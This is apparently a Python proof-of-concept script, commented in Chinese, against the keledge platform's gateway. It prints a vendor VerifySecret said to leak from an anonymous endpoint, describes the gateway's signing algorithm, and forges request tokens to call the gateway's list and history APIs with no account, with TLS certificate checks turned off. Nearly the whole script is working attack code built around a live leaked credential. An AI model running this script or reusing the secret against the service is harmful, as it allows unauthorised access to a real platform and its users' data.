#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
可知平台（keledge）：泄露的供应商 VerifySecret 即 gateway 签名盐
================================================================
- 密钥来源: mgapi.keledge.com /Organization/Detail 匿名泄露
    VerifyAppId=65, VerifySecret=OI2W_Y12w%2H98ad1xae1
- 网关入口: https://gateway.keledge.com/transfer
- 签名算法: Token = sha1( concat + VerifySecret )
    concat = 按 key 的小写排序后，以 "k=v" 直接拼接（无分隔符）
- AppId = 65
前置: 无需任何账号/登录态；密钥直接来自匿名可读接口，不需要前端逆向。
"""
import hashlib, uuid, urllib.parse, urllib.request, ssl

SALT = 'OI2W_Y12w%2H98ad1xae1'   # = VerifySecret（mgapi Organization/Detail 泄露）
BASE = 'https://gateway.keledge.com/transfer'
APP_ID = 65

def forge(params):
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()

def base_params(api):
    return {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': api, 'BridgePlatformName': 'kezhi_web',
        'random': '0.00349', 'nonce': str(uuid.uuid4()),
        'AppId': APP_ID,
        'timestamp': '2026-11-11 08:15:47',
        'apiversion': '1.0', 'appversion': '1.9.0',
    }

def call(api, method='GET', extra=None):
    p = base_params(api)
    if extra:
        p.update(extra)
    p['Token'] = forge(p)
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    url = BASE + api
    data = None
    if method == 'GET':
        url += '?' + urllib.parse.urlencode(p)
    else:
        data = urllib.parse.urlencode(p).encode()
    req = urllib.request.Request(url, data=data,
                                 headers={'User-Agent': 'Mozilla/5.0',
                                          'Content-Type': 'application/x-www-form-urlencoded'})
    r = urllib.request.urlopen(req, timeout=25, context=ctx)
    return r.status, r.read().decode('utf-8', 'replace')

if __name__ == '__main__':
    for api in ['/v1/api/aqr/list', '/v1/api/history/list?ps=1&cp=1']:
        # note: for GET, business params must be part of signed params; build accordingly
        s, b = call(api)
        print(f'[{s}] {api} -> {b[:300]}\n')